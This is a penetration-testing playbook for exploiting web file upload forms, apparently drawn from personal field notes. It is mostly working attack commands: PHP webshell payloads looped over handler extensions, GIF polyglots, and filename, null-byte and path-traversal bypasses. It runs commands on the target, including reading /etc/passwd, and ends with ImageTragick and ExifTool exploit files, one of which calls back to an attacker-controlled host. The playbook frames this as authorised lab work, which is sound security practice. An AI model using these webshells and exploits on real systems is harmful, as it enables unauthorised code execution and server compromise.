> **Purpose:** an upload form that trusts the filename is a direct path to code execution. The bug is not "I can upload a file" — it is "the server stores my file where the web server will execute it". Work through the upload control in order: where the file lands, what the name becomes, what type it claims to be, and what the server actually validates. One broken check is enough.

## Detect the upload surface

### Step 01 — Find and fingerprint the form

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
ffuf -u "http://<TARGET_IP>/FUZZ" -w <WORDLIST> -mr "type=[\"']file[\"']"
curl -sS "http://<TARGET_IP>/<PATH>" | grep -iE "form|input|upload|enctype"
curl -sS -I -X OPTIONS "http://<TARGET_IP>/<PATH>"
```

**Look for:** a `multipart/form-data` form, an `input type="file"`, and the allowed methods on the endpoint.
**Decision:** an upload field exists → Step 02. The endpoint also accepts `PUT` → test raw-body upload as well as the form.
**Next:** Step 02.
**Common mistake:** testing only the visible form. Upload fields also live in profile avatars, support tickets, importers, and API endpoints found in JavaScript.
**Evidence:** the endpoint, the field name, and the accepted methods.

## Baseline

### Step 02 — Upload a harmless file and find it

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
echo "upload baseline" > test.txt
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -F "uploadFile=@test.txt;type=text/plain" -F "submit=Upload"
curl -sS -I "http://<TARGET_IP>/uploads/test.txt"
curl -sS "http://<TARGET_IP>/uploads/test.txt"
```

**Look for:** a success message, a returned path, or the file served from a predictable directory.
**Decision:** the file is retrievable → Step 03. Upload succeeds but the path is hidden → read the response JSON, source, or `Location` header; try `/uploads/`, `/files/`, `/images/`.
**Next:** Step 03.
**Common mistake:** assuming the file is stored under the same directory as the form. The response often leaks the real path; if not, fuzz for it.
**Evidence:** the uploaded name, the stored path, and the retrieval URL.

## Exploit

### Step 03 — Test the extension filter

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
for ext in php php5 phtml phar php7 php8 pHp; do echo "<?php system(\$_GET['cmd']); ?>" > "shell.$ext"; curl -sS -o /dev/null -w "$ext %{http_code}\n" -X POST "http://<TARGET_IP>/<PATH>" -F "uploadFile=@shell.$ext"; done
curl -sS "http://<TARGET_IP>/uploads/shell.phtml?cmd=id"
curl -sS "http://<TARGET_IP>/uploads/shell.php?cmd=id"
```

**Look for:** an accepted extension and `uid=` when you request the file with `?cmd=id`.
**Decision:** the file executes → you have RCE; capture proof and go to Step 06. The file uploads but downloads as source → the extension is not mapped to PHP; try another handler extension in Step 04.
**Next:** Step 04 or Step 06.
**Common mistake:** deleting the test file before checking every extension. Keep a table of extension → accepted → executed.
**Evidence:** the accepted extension, the URL, and the command output.

### Step 04 — Bypass content-type and magic-byte checks

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -F "uploadFile=@shell.php;type=image/gif"
printf 'GIF89a;<?php system($_GET["cmd"]); ?>' > shell.gif.php
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -F "uploadFile=@shell.gif.php;type=image/gif"
curl -sS "http://<TARGET_IP>/uploads/shell.gif.php?cmd=id"
```

**Look for:** acceptance after a fake `Content-Type`, and execution of a polyglot that starts with a valid image header.
**Decision:** either bypass works → Step 05 to fix the filename, then execute. Both blocked → the server checks real content; a valid image with an embedded payload or an SVG may still pass.
**Next:** Step 05.
**Common mistake:** believing the `Content-Type` check is real. It is client-supplied; the server must inspect the bytes, and many do not.
**Evidence:** the request headers, the accepted file, and the execution result.

### Step 05 — Bypass the filename and path filter

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -F "uploadFile=@shell.php;filename=shell.php.jpg"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -F "uploadFile=@shell.php;filename=shell.pHp"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -F "uploadFile=@shell.php;filename=../../shell.php"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -F "uploadFile=@shell.php;filename=shell.php%00.jpg"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -F "uploadFile=@.htaccess"
```

**Look for:** a stored filename that keeps a `.php` handler despite the check, or a path that escapes the upload directory.
**Decision:** one variant lands in an executable location → Step 06. The name is rewritten safely → stop and report the validation as working.
**Next:** Step 06.
**Common mistake:** using a null byte against a modern runtime. PHP 5.3+ and most current stacks reject it; try double extensions and case variation first.
**Evidence:** the submitted filename, the stored filename, and the final path.

### Step 06 — Execute and prove impact

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** an uploaded file in an executable location. Only use a harmless command; this is code execution on the target.

```bash
curl -sS "http://<TARGET_IP>/uploads/shell.php?cmd=id"
curl -sS "http://<TARGET_IP>/uploads/shell.php?cmd=uname%20-a"
curl -sS "http://<TARGET_IP>/uploads/shell.php?cmd=cat%20/etc/passwd"
```

**Look for:** `uid=` and command output that matches the target OS.
**Decision:** execution confirmed → enumerate locally and remove the shell when done. No execution but the file is served → the impact is stored content (XSS, phishing) or a file-read primitive, not RCE.
**Next:** Linux privilege escalation or the relevant service page.
**Common mistake:** leaving the webshell in place. Record the path, capture output, and delete it if the scope allows.
**Evidence:** the upload request, the file URL, the command output, and the cleanup.

## Exploit the image pipeline

### Step 07 — ImageMagick / ImageTragick

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

**Prerequisites:** an upload or image-processing feature that shells out to ImageMagick (`convert`, `mogrify`, thumbnail or PDF preview), and a callback listener you control.

```bash
# CVE-2016-3714: MVG with an embedded command
cat > /tmp/tragick.mvg <<'EOF'
push graphic-context
viewbox 0 0 640 480
fill 'url(https://<ATTACKER_IP>:<LOCAL_PORT>/x.png"|id > /tmp/it.out")'
pop graphic-context
EOF
curl -sS -F "file=@/tmp/tragick.mvg;type=image/png;filename=tragick.png" \
  "http://<TARGET_IP>:<TARGET_PORT>/<PATH>"
```

```bash
# confirm the callback or the command output, then check the processed response
python3 -m http.server <LOCAL_PORT>
curl -sS "http://<TARGET_IP>:<TARGET_PORT>/<PATH>" | head -20
```

**Look for:** a GET for `/x.png` in the listener log, or `uid=` inside a generated thumbnail, preview or PDF.
**Decision:** callback or output appears → the pipeline executes delegate commands; capture the version and use a reverse shell for interactive proof. No callback → the policy file may restrict delegates, or the file was never handed to ImageMagick; confirm the processor in the response headers and the error text first.
**Next:** prove impact with an interactive command, then evidence capture.
**Common mistake:** uploading the MVG as `image/png` and assuming rejection means the bug is patched. Version and policy matter more than the MIME type; check `convert -version` on the target if you have a shell, or the `Server`/`X-Powered-By` headers from the response.
**Evidence:** the crafted file, the upload request, the callback with timestamp, and the processed artefact containing the output.

### Step 08 — ExifTool DjVu metadata

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

**Prerequisites:** an upload path where metadata is read by an unpatched ExifTool (CVE-2021-22204), plus a listener.

```bash
# CVE-2021-22204: an annotation that ExifTool's DjVu parser evaluates as Perl
printf '(metadata\n"\\\n" . qx{id} . \\\n")\n' > /tmp/anno.txt
djvumake /tmp/pwn.djvu INFO=1,1 BG=1 /tmp/anno.txt FORM:ANNO
exiftool /tmp/pwn.djvu          # local sanity check: qx{id} runs on your own box
curl -sS -F "file=@/tmp/pwn.djvu;filename=pwn.jpg" "http://<TARGET_IP>:<TARGET_PORT>/<PATH>"
```

```bash
# if djvumake is not installed, use the public PoC (Exploit-DB 49837) and swap in your command
searchsploit -p 49837
```

**Look for:** the command firing when the server runs `exiftool` on the upload — a callback, a file written by the target user, or output in the response that renders metadata.
**Decision:** the command runs → the metadata parser is the execution path; note the ExifTool version and whether the app reads metadata on upload or on display. Nothing fires → ExifTool is patched (12.24+), or the upload path does not call it; move back to handler-based upload.
**Next:** evidence capture and cleanup of the crafted file.
**Common mistake:** assuming every image upload reaches ExifTool. Local libraries (PIL, sharp) often strip metadata without invoking it; confirm which component reads the file before crafting the payload.
**Evidence:** the file, the trigger action, and the command result or callback timestamp.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| Upload field found | Baseline a text file (Step 02) | Assume RCE |
| File retrievable | Try PHP extensions (Step 03) | Stop at a successful upload |
| Uploaded file shows source | Try another handler (Step 04) | Call it RCE |
| Extension filtered | Content-type or polyglot (Step 04) | Delete evidence |
| Name rewritten | Path or double extension (Step 05) | Keep guessing blindly |
| Execution works | Prove `id`, then clean up (Step 06) | Leave the shell online |
| Images are processed server-side | ImageMagick / ExifTool path (Steps 07-08) | Assume the file is only stored |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `File type not allowed` | Extension or MIME check | Try an allowed extension and magic bytes |
| Upload succeeds, 404 on retrieve | Stored outside the webroot | Find the path in the response or source |
| File downloads as text | Extension not handled | Try `phtml`, `phar`, or a config file |
| `403` on the uploaded file | Execution blocked in the directory | Try another directory or a `.htaccess` override |
| Image upload rejected | Real content validation | Use a valid image polyglot |
| Shell runs once then 500 | Syntax error in payload | Test the file locally with `php -l` |

## Evidence

- The upload endpoint, field name, and any authentication used.
- The validation that failed (extension, MIME, magic bytes, name, path).
- The stored path and the retrieval URL.
- The command output proving execution.
- Cleanup of the uploaded file.

## References

- `man curl`, `man ffuf`.
- OWASP file upload cheat sheet: <https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html>
- PortSwigger file upload: <https://portswigger.net/web-security/file-upload>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `curl`, `php` and `ffuf`. No target was contacted, so every step is **Documented**. Handler mappings and validation behaviour are environment dependent; Steps 06–08 are **Conditional** — Step 06 leaves a file on the target, and Steps 07–08 only run against an authorised lab with a callback listener you control.
